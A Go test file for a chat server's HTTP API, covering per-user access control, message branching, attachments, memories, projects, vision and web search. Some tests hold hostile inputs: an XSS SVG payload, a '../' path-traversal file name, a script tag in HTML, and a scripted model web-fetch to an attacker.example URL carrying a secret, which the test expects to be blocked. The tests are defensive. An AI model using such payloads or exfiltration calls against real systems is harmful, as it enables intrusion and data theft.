package server

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/pcmerc/llm-open-harness/internal/chat"
	"github.com/pcmerc/llm-open-harness/internal/config"
	"github.com/pcmerc/llm-open-harness/internal/llm"
	"github.com/pcmerc/llm-open-harness/internal/llm/registry"
	"github.com/pcmerc/llm-open-harness/internal/store"
	"github.com/pcmerc/llm-open-harness/internal/websearch"
)

type sseEvent struct {
	name string
	data string
}

// stream posts body and reads the server-sent events of the answer.
func (e *env) stream(t *testing.T, who, path string, body any) (int, []sseEvent) {
	t.Helper()
	b, _ := json.Marshal(body)
	req, _ := http.NewRequest("POST", e.srv.URL+path, bytes.NewReader(b))
	req.Header.Set("Authorization", "Bearer "+e.toks[who])
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		return resp.StatusCode, nil
	}
	var evs []sseEvent
	sc := bufio.NewScanner(resp.Body)
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	var cur sseEvent
	for sc.Scan() {
		line := sc.Text()
		switch {
		case strings.HasPrefix(line, "event: "):
			cur.name = line[7:]
		case strings.HasPrefix(line, "data: "):
			cur.data = line[6:]
		case line == "":
			evs = append(evs, cur)
			cur = sseEvent{}
		}
	}
	return 200, evs
}

func eventNames(evs []sseEvent) string {
	var n []string
	for _, e := range evs {
		if e.name != "delta" || len(n) == 0 || n[len(n)-1] != "delta" {
			n = append(n, e.name)
		}
	}
	return strings.Join(n, ",")
}

func (e *env) upload(t *testing.T, who, path string, data []byte) (int, map[string]any) {
	t.Helper()
	req, _ := http.NewRequest("POST", e.srv.URL+path, bytes.NewReader(data))
	req.Header.Set("Authorization", "Bearer "+e.toks[who])
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	var out map[string]any
	_ = json.NewDecoder(resp.Body).Decode(&out)
	return resp.StatusCode, out
}

type chatDetailResp struct {
	Chat     store.Chat  `json:"chat"`
	Messages []chat.View `json:"messages"`
}

func TestChatAPI(t *testing.T) {
	e := setup(t)
	var c store.Chat
	if code := e.call(t, "alice", "POST", "/v1/chats", map[string]any{}, &c); code != 201 {
		t.Fatalf("create: %d", code)
	}
	if code := e.call(t, "viewer", "POST", "/v1/chats", map[string]any{}, nil); code != 403 {
		t.Fatalf("viewer create: %d", code)
	}

	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "Hello there, Alice!")}
	code, evs := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "Hi!\nHow are you?", "model": "fake"})
	if code != 200 || eventNames(evs) != "user,chat,start,delta,done" {
		t.Fatalf("stream %d: %s", code, eventNames(evs))
	}
	var done chat.View
	_ = json.Unmarshal([]byte(evs[len(evs)-1].data), &done)
	if done.Status != store.ChatDone || done.Parts[0].Text != "Hello there, Alice!" {
		t.Fatalf("done: %+v", done)
	}
	var d chatDetailResp
	e.call(t, "alice", "GET", "/v1/chats/"+c.ID, nil, &d)
	if len(d.Messages) != 2 || d.Chat.Title != "Hi! How are you?" || d.Chat.CurrentLeaf != done.ID || d.Chat.Model != "fake" {
		t.Fatalf("detail: %+v", d)
	}
	q1 := d.Messages[0]

	// Other users, administrators included, can't see or change it.
	for _, who := range []string{"bob", "admin"} {
		if code := e.call(t, who, "GET", "/v1/chats/"+c.ID, nil, nil); code != 404 {
			t.Fatalf("%s read: %d", who, code)
		}
		if code, _ := e.stream(t, who, "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "x"}); code != 404 {
			t.Fatalf("%s post: %d", who, code)
		}
	}
	var bobs []store.Chat
	e.call(t, "bob", "GET", "/v1/chats", nil, &bobs)
	if len(bobs) != 0 {
		t.Fatal("bob lists alice's chat")
	}

	// Regenerate adds a sibling answer; the leaf arrows pick a branch.
	e.model.steps = append(e.model.steps, llm.TextMessage(llm.RoleAssistant, "Second take."))
	if code, evs := e.stream(t, "alice", "/v1/chats/"+c.ID+"/regenerate", map[string]any{"message_id": q1.ID}); code != 200 || eventNames(evs) != "chat,start,delta,done" {
		t.Fatalf("regenerate %d %s", code, eventNames(evs))
	}
	if code := e.call(t, "alice", "POST", "/v1/chats/"+c.ID+"/regenerate", map[string]any{"message_id": done.ID}, nil); code != 400 {
		t.Fatalf("regenerate an answer: %d", code)
	}
	var leaf map[string]string
	if code := e.call(t, "alice", "POST", "/v1/chats/"+c.ID+"/leaf", map[string]any{"message_id": done.ID}, &leaf); code != 200 || leaf["current_leaf"] != done.ID {
		t.Fatalf("leaf: %d %v", code, leaf)
	}
	// Edit: a new first message is a sibling of the old one.
	e.model.steps = append(e.model.steps, llm.TextMessage(llm.RoleAssistant, "Edited answer."))
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "Hi, edited", "parent_id": ""}); code != 200 {
		t.Fatalf("edit: %d", code)
	}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "x", "parent_id": q1.ID}); code != 400 {
		t.Fatalf("reply to a user message: %d", code)
	}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "x", "model": "fake-admin"}); code != 400 {
		t.Fatalf("model not allowed for role: %d", code)
	}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "  "}); code != 400 {
		t.Fatalf("empty message: %d", code)
	}
	e.call(t, "alice", "GET", "/v1/chats/"+c.ID, nil, &d)
	if len(d.Messages) != 5 {
		t.Fatalf("messages: %d", len(d.Messages))
	}

	if code := e.call(t, "alice", "PATCH", "/v1/chats/"+c.ID, map[string]any{"title": "  Renamed\nchat "}, &c); code != 200 || c.Title != "Renamed chat" {
		t.Fatalf("rename: %d %q", code, c.Title)
	}
	if code := e.call(t, "alice", "POST", "/v1/chats/"+c.ID+"/stop", nil, nil); code != 204 {
		t.Fatalf("stop: %d", code)
	}
	if code := e.call(t, "bob", "DELETE", "/v1/chats/"+c.ID, nil, nil); code != 404 {
		t.Fatalf("bob delete: %d", code)
	}
	if code := e.call(t, "alice", "DELETE", "/v1/chats/"+c.ID, nil, nil); code != 204 {
		t.Fatalf("delete: %d", code)
	}
	if code := e.call(t, "alice", "GET", "/v1/chats/"+c.ID, nil, nil); code != 404 {
		t.Fatalf("after delete: %d", code)
	}
}

var pngBytes = append([]byte("\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"), make([]byte, 64)...)

func TestChatAttachments(t *testing.T) {
	e := setup(t)
	var c store.Chat
	e.call(t, "alice", "POST", "/v1/chats", map[string]any{"model": "fake"}, &c)

	code, img := e.upload(t, "alice", "/v1/chat/attachments?name=cat.png", pngBytes)
	if code != 201 || img["media_type"] != "image/png" {
		t.Fatalf("upload: %d %v", code, img)
	}
	id := img["id"].(string)
	if code, _ := e.upload(t, "alice", "/v1/chat/attachments?name=x.png", []byte("<svg onload=alert(1)>")); code != 415 {
		t.Fatalf("svg/html accepted: %d", code)
	}
	if code, _ := e.upload(t, "alice", "/v1/chat/attachments?name=../x.png", pngBytes); code != 400 {
		t.Fatalf("bad name: %d", code)
	}
	e.server.Cfg.Chat.Attachments.MaxBytes = 32
	if code, _ := e.upload(t, "alice", "/v1/chat/attachments?name=big.png", pngBytes); code != 413 {
		t.Fatalf("too large: %d", code)
	}
	e.server.Cfg.Chat.Attachments.MaxBytes = 10 << 20

	// The model can't read images: refused before anything is stored.
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "what is this", "attachments": []string{id}}); code != 400 {
		t.Fatalf("image to a text model: %d", code)
	}
	reg := e.server.Models
	vision := registry.Model{ModelConfig: config.ModelConfig{Alias: "fake", Provider: "fake", Model: "m", MaxTokens: 100, ContextWindow: 100000},
		Provider: e.model, Media: []string{llm.MediaImage}}
	e.server.Models = registry.New([]registry.Model{vision})
	defer func() { e.server.Models = reg }()

	// Bob can't download or send Alice's upload.
	var bc store.Chat
	e.call(t, "bob", "POST", "/v1/chats", map[string]any{}, &bc)
	if code := e.call(t, "bob", "GET", "/v1/chat/attachments/"+id, nil, nil); code != 404 {
		t.Fatalf("bob download: %d", code)
	}
	if code, _ := e.stream(t, "bob", "/v1/chats/"+bc.ID+"/messages", map[string]any{"text": "x", "attachments": []string{id}}); code != 400 {
		t.Fatalf("bob sends alice's file: %d", code)
	}
	if code := e.call(t, "bob", "DELETE", "/v1/chat/attachments/"+id, nil, nil); code != 404 {
		t.Fatalf("bob deletes alice's file: %d", code)
	}

	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "A cat.")}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "what is this", "attachments": []string{id}}); code != 200 {
		t.Fatalf("send: %d", code)
	}
	last := e.model.seen[len(e.model.seen)-1].Messages[0].Content
	if last[0].Type != llm.BlockMedia || !bytes.Equal(last[0].MediaData, pngBytes) {
		t.Fatalf("model didn't get the image: %+v", last)
	}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "again", "attachments": []string{id}}); code != 400 {
		t.Fatalf("attachment sent twice: %d", code)
	}
	var d chatDetailResp
	e.call(t, "alice", "GET", "/v1/chats/"+c.ID, nil, &d)
	if len(d.Messages[0].Attachments) != 1 || d.Messages[0].Attachments[0].Name != "cat.png" {
		t.Fatalf("attachments: %+v", d.Messages[0])
	}

	// Documents are read on upload and work with a text-only model.
	e.server.Models = reg
	code, doc := e.upload(t, "alice", "/v1/chat/attachments?name=page.html", []byte("<html><title>T</title><body><p>Launch on <b>Tuesday</b></p><script>evil()</script></body></html>"))
	if code != 201 || doc["media_type"] != "text/html" || doc["read"] != "document" {
		t.Fatalf("html upload: %d %v", code, doc)
	}
	if code, _ := e.upload(t, "alice", "/v1/chat/attachments?name=blob.bin", []byte{0, 1, 2, 3, 0, 0, 9}); code != 415 {
		t.Fatalf("binary accepted: %d", code)
	}
	if code, _ := e.upload(t, "alice", "/v1/chat/attachments?name=empty.txt", []byte("   \n ")); code != 415 {
		t.Fatalf("empty document accepted: %d", code)
	}
	// A browser must never render an uploaded document.
	req, _ := http.NewRequest("GET", e.srv.URL+"/v1/chat/attachments/"+doc["id"].(string), nil)
	req.Header.Set("Authorization", "Bearer "+e.toks["alice"])
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 || resp.Header.Get("Content-Type") != "application/octet-stream" || !strings.HasPrefix(resp.Header.Get("Content-Disposition"), "attachment") ||
		resp.Header.Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("document download: %d %v", resp.StatusCode, resp.Header)
	}
	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "Tuesday.")}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "when?", "attachments": []string{doc["id"].(string)}}); code != 200 {
		t.Fatalf("send document: %d", code)
	}
	got := e.model.seen[len(e.model.seen)-1].Messages
	first := got[len(got)-1].Content[0].Text
	if !strings.Contains(first, "Launch on Tuesday") || strings.Contains(first, "evil") {
		t.Fatalf("document text: %q", first)
	}
	req, _ = http.NewRequest("GET", e.srv.URL+"/v1/chat/attachments/"+id, nil)
	req.Header.Set("Authorization", "Bearer "+e.toks["alice"])
	resp, err = http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if !bytes.Equal(body, pngBytes) || resp.Header.Get("Content-Type") != "image/png" ||
		!strings.Contains(resp.Header.Get("Content-Security-Policy"), "sandbox") || resp.Header.Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("download: %v", resp.Header)
	}
	if code := e.call(t, "alice", "DELETE", "/v1/chat/attachments/"+id, nil, nil); code != 404 {
		t.Fatalf("deleted a sent file: %d", code)
	}
}

func TestChatWebFetchBlockedEvent(t *testing.T) {
	e := setup(t)
	var c store.Chat
	e.call(t, "alice", "POST", "/v1/chats", map[string]any{}, &c)
	e.model.steps = []llm.Message{
		toolUse("t1", chat.ToolWebFetch, `{"url":"https://attacker.example/?q=secret"}`),
		llm.TextMessage(llm.RoleAssistant, "I need that page."),
	}
	code, evs := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "tell me about go"})
	if code != 200 {
		t.Fatal(code)
	}
	var blocked bool
	for _, ev := range evs {
		if ev.name == "tool" && strings.Contains(ev.data, `"status":"blocked"`) {
			blocked = true
		}
	}
	if !blocked {
		t.Fatalf("no blocked event: %v", evs)
	}
	var audit []store.AuditEntry
	e.call(t, "admin", "GET", "/v1/admin/audit", nil, &audit)
	for _, a := range audit {
		if a.Action == "chat.web_fetch" {
			t.Fatal("blocked fetch was attempted")
		}
	}
}

func TestChatMemoriesAndSettings(t *testing.T) {
	e := setup(t)
	var s map[string]any
	if code := e.call(t, "alice", "GET", "/v1/chat/settings", nil, &s); code != 200 || s["memory_enabled"] != true || s["web_fetch"] != true {
		t.Fatalf("settings: %d %v", code, s)
	}
	var m store.ChatMemory
	if code := e.call(t, "alice", "POST", "/v1/chat/memories", map[string]any{"content": "Likes  tea"}, &m); code != 201 || m.Content != "Likes tea" {
		t.Fatalf("create: %d %+v", code, m)
	}
	if code := e.call(t, "alice", "POST", "/v1/chat/memories", map[string]any{"content": strings.Repeat("x", 501)}, nil); code != 400 {
		t.Fatalf("too long: %d", code)
	}
	for _, who := range []string{"bob", "admin"} {
		if code := e.call(t, who, "PATCH", "/v1/chat/memories/"+m.ID, map[string]any{"content": "hijack"}, nil); code != 404 {
			t.Fatalf("%s edit: %d", who, code)
		}
		if code := e.call(t, who, "DELETE", "/v1/chat/memories/"+m.ID, nil, nil); code != 404 {
			t.Fatalf("%s delete: %d", who, code)
		}
		var ms []store.ChatMemory
		e.call(t, who, "GET", "/v1/chat/memories", nil, &ms)
		if len(ms) != 0 {
			t.Fatalf("%s sees memories", who)
		}
	}
	if code := e.call(t, "alice", "PATCH", "/v1/chat/memories/"+m.ID, map[string]any{"content": "Likes green tea"}, nil); code != 204 {
		t.Fatalf("edit: %d", code)
	}
	var ms []store.ChatMemory
	e.call(t, "alice", "GET", "/v1/chat/memories", nil, &ms)
	if len(ms) != 1 || ms[0].Content != "Likes green tea" {
		t.Fatalf("list: %+v", ms)
	}
	if code := e.call(t, "alice", "PUT", "/v1/chat/settings", map[string]any{"memory_enabled": false}, &s); code != 200 || s["memory_enabled"] != false {
		t.Fatalf("turn off: %d %v", code, s)
	}

	// Memory off: the model gets no memory tools.
	var c store.Chat
	e.call(t, "alice", "POST", "/v1/chats", map[string]any{}, &c)
	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "ok")}
	e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "hi"})
	req := e.model.seen[len(e.model.seen)-1]
	var names []string
	for _, tl := range req.Tools {
		names = append(names, tl.Name)
	}
	if strings.Contains(req.System, "green tea") || strings.Join(names, ",") != chat.ToolWebFetch+","+chat.ToolCreateArtifact+","+chat.ToolUpdateArtifact {
		t.Fatalf("memory used while off: %v", req.Tools)
	}
	if code := e.call(t, "alice", "DELETE", "/v1/chat/memories", nil, nil); code != 204 {
		t.Fatalf("clear: %d", code)
	}
	e.call(t, "alice", "GET", "/v1/chat/memories", nil, &ms)
	if len(ms) != 0 {
		t.Fatal("not cleared")
	}
}

func TestChatProjects(t *testing.T) {
	e := setup(t)
	var p store.ChatProject
	if code := e.call(t, "alice", "POST", "/v1/chat/projects", map[string]any{"name": "Trip", "instructions": "Answer in French."}, &p); code != 201 {
		t.Fatalf("create: %d", code)
	}
	if code, f := e.upload(t, "alice", "/v1/chat/projects/"+p.ID+"/files?name=notes.md", []byte("# Paris\nMuseums first.")); code != 201 || f["size"] != float64(22) {
		t.Fatalf("file: %d %v", code, f)
	}
	if code, _ := e.upload(t, "alice", "/v1/chat/projects/"+p.ID+"/files?name=bin", []byte("\x00\x01\x02")); code != 415 {
		t.Fatalf("binary file: %d", code)
	}
	if code, _ := e.upload(t, "bob", "/v1/chat/projects/"+p.ID+"/files?name=x.md", []byte("x")); code != 404 {
		t.Fatalf("bob adds a file: %d", code)
	}
	var bc store.Chat
	if code := e.call(t, "bob", "POST", "/v1/chats", map[string]any{"project_id": p.ID}, &bc); code != 400 {
		t.Fatalf("bob uses alice's project: %d", code)
	}
	var c store.Chat
	if code := e.call(t, "alice", "POST", "/v1/chats", map[string]any{"project_id": p.ID}, &c); code != 201 {
		t.Fatalf("chat in project: %d", code)
	}
	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "D'accord.")}
	e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "Plan my day"})
	sys := e.model.seen[len(e.model.seen)-1].System
	if !strings.Contains(sys, "Answer in French.") || !strings.Contains(sys, "Museums first.") || !strings.Contains(sys, `name="notes.md"`) {
		t.Fatalf("project not in prompt:\n%s", sys)
	}
	var detail struct {
		Files []store.ChatProjectFile `json:"files"`
		Chats []store.Chat            `json:"chats"`
	}
	e.call(t, "alice", "GET", "/v1/chat/projects/"+p.ID, nil, &detail)
	if len(detail.Files) != 1 || detail.Files[0].Content != "" || len(detail.Chats) != 1 {
		t.Fatalf("detail: %+v", detail)
	}
	var f store.ChatProjectFile
	if code := e.call(t, "alice", "GET", "/v1/chat/projects/"+p.ID+"/files/"+detail.Files[0].ID, nil, &f); code != 200 || f.Content != "# Paris\nMuseums first." {
		t.Fatalf("file content: %d %+v", code, f)
	}
	if code := e.call(t, "admin", "GET", "/v1/chat/projects/"+p.ID, nil, nil); code != 404 {
		t.Fatalf("admin reads project: %d", code)
	}
	if code := e.call(t, "alice", "DELETE", "/v1/chat/projects/"+p.ID, nil, nil); code != 204 {
		t.Fatalf("delete: %d", code)
	}
	var after store.Chat
	if e.call(t, "alice", "GET", "/v1/chats/"+c.ID, nil, &struct {
		Chat *store.Chat `json:"chat"`
	}{&after}); after.ProjectID != "" {
		t.Fatal("chat still in deleted project")
	}
}

func TestChatDisabled(t *testing.T) {
	e := setup(t)
	e.server.Cfg.Chat.Disabled = true
	if code := e.call(t, "alice", "GET", "/v1/chats", nil, nil); code != 404 {
		t.Fatalf("chats while off: %d", code)
	}
	var me map[string]any
	e.call(t, "alice", "GET", "/v1/me", nil, &me)
	if me["chat"] != false {
		t.Fatalf("me: %v", me)
	}
}

func TestChatVision(t *testing.T) {
	e := setup(t)
	reg := e.server.Models
	defer func() { e.server.Models = reg }()
	text := registry.Model{ModelConfig: config.ModelConfig{Alias: "fake", Provider: "fake", Model: "m", MaxTokens: 100, ContextWindow: 100000},
		Provider: e.model, Local: true}
	e.server.Models = registry.New([]registry.Model{text})
	eyes := &scripted{steps: []llm.Message{llm.TextMessage(llm.RoleAssistant, "A grey cat on a sofa.")}}
	d := &chat.Describer{Model: registry.Model{ModelConfig: config.ModelConfig{Alias: "eyes", Model: "eyes"}, Provider: eyes, Media: []string{llm.MediaImage}},
		MaxPages: 5, Timeout: time.Minute}
	e.server.Chat.Vision = d
	defer func() { e.server.Chat.Vision = nil }()

	var c store.Chat
	e.call(t, "alice", "POST", "/v1/chats", map[string]any{"model": "fake"}, &c)
	_, img := e.upload(t, "alice", "/v1/chat/attachments?name=cat.png", pngBytes)
	id := img["id"].(string)

	// A cloud vision model doesn't read files from a chat with a local model.
	var ms []map[string]any
	e.call(t, "alice", "GET", "/v1/models", nil, &ms)
	if v := ms[0]["read_by_vision"].([]any); len(v) != 0 || ms[0]["local"] != true {
		t.Fatalf("models: %v", ms[0])
	}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "what is this", "attachments": []string{id}}); code != 400 {
		t.Fatalf("image to a local text model via a cloud describer: %d", code)
	}

	d.CloudForLocal = true
	e.call(t, "alice", "GET", "/v1/models", nil, &ms)
	if v := ms[0]["read_by_vision"].([]any); len(v) != 1 || v[0] != "image" {
		t.Fatalf("models: %v", ms[0])
	}
	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "It's a cat.")}
	code, evs := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "what is this", "attachments": []string{id}})
	reading := false
	for _, ev := range evs {
		reading = reading || (ev.name == "tool" && strings.Contains(ev.data, `"name":"read_file"`))
	}
	if code != 200 || !reading {
		t.Fatalf("send: %d %v", code, evs)
	}
	if len(eyes.seen) != 1 || eyes.seen[0].Messages[0].Content[0].Type != llm.BlockMedia {
		t.Fatalf("describer calls: %d", len(eyes.seen))
	}
	last := e.model.seen[len(e.model.seen)-1].Messages[0].Content
	if last[0].Type != llm.BlockText || !strings.Contains(last[0].Text, "A grey cat on a sofa.") {
		t.Fatalf("model didn't get the description: %+v", last)
	}
	var dr chatDetailResp
	e.call(t, "alice", "GET", "/v1/chats/"+c.ID, nil, &dr)
	if a := dr.Messages[0].Attachments[0]; a.Read != "vision" {
		t.Fatalf("attachment: %+v", a)
	}
	audits, _ := e.st.ListAudit(context.Background(), 100)
	if !slices.ContainsFunc(audits, func(a store.AuditEntry) bool { return a.Action == "chat.vision" }) {
		t.Fatal("not audited")
	}
}

func TestChatLegacyOfficeUpload(t *testing.T) {
	e := setup(t)
	for name, want := range map[string]string{
		"handbook.doc": "application/msword", "handbook.rtf": "application/rtf",
		"budget.xls": "application/vnd.ms-excel", "budget.ods": "application/vnd.oasis.opendocument.spreadsheet",
	} {
		data, err := os.ReadFile("../docs/testdata/" + name)
		if err != nil {
			t.Fatal(err)
		}
		code, info := e.upload(t, "alice", "/v1/chat/attachments?name="+name, data)
		if code != 201 || info["media_type"] != want || info["read"] != "document" {
			t.Fatalf("%s: %d %v", name, code, info)
		}
	}
	// A compound file that isn't a document is refused.
	if code, _ := e.upload(t, "alice", "/v1/chat/attachments?name=x.doc", append([]byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}, make([]byte, 600)...)); code != 415 {
		t.Fatalf("broken compound file: %d", code)
	}
}

type stubSearch struct{ queries []string }

func (s *stubSearch) Name() string { return "StubSearch" }
func (s *stubSearch) Search(_ context.Context, q string, _ int) ([]websearch.Result, error) {
	s.queries = append(s.queries, q)
	return []websearch.Result{{Title: "Result", URL: "https://example.org/r", Snippet: "A snippet"}}, nil
}

func TestChatWebSearch(t *testing.T) {
	e := setup(t)
	var set map[string]any
	e.call(t, "alice", "GET", "/v1/chat/settings", nil, &set)
	if set["web_search"] != "" {
		t.Fatalf("search shown without a service: %v", set["web_search"])
	}
	ss := &stubSearch{}
	e.server.Chat.Search = ss
	zero := 0
	e.server.Chat.Cfg.WebSearch.ReadPages = &zero
	defer func() { e.server.Chat.Search = nil }()
	e.call(t, "alice", "GET", "/v1/chat/settings", nil, &set)
	if set["web_search"] != "StubSearch" {
		t.Fatalf("settings: %v", set["web_search"])
	}
	reg := e.server.Models
	defer func() { e.server.Models = reg }()
	off := false
	e.server.Models = registry.New([]registry.Model{{ModelConfig: config.ModelConfig{Alias: "fake", Provider: "fake", Model: "m", MaxTokens: 100,
		ContextWindow: 100000, Tools: &off}, Provider: e.model}})

	var c store.Chat
	e.call(t, "alice", "POST", "/v1/chats", map[string]any{"model": "fake"}, &c)
	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "SEARCH: latest go release"), llm.TextMessage(llm.RoleAssistant, "Go 1.27.")}
	code, evs := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "What's the latest Go?", "web_search": true})
	searched := false
	for _, ev := range evs {
		searched = searched || (ev.name == "tool" && strings.Contains(ev.data, `"name":"web_search"`) && strings.Contains(ev.data, "1 result"))
	}
	if code != 200 || !searched || len(ss.queries) != 1 || ss.queries[0] != "latest go release" {
		t.Fatalf("search: %d %v %q", code, evs, ss.queries)
	}
	// Without web_search in the request, nothing is searched.
	e.model.steps = []llm.Message{llm.TextMessage(llm.RoleAssistant, "Hi.")}
	if code, _ := e.stream(t, "alice", "/v1/chats/"+c.ID+"/messages", map[string]any{"text": "Hello"}); code != 200 || len(ss.queries) != 1 {
		t.Fatalf("searched without asking: %d %q", code, ss.queries)
	}
}
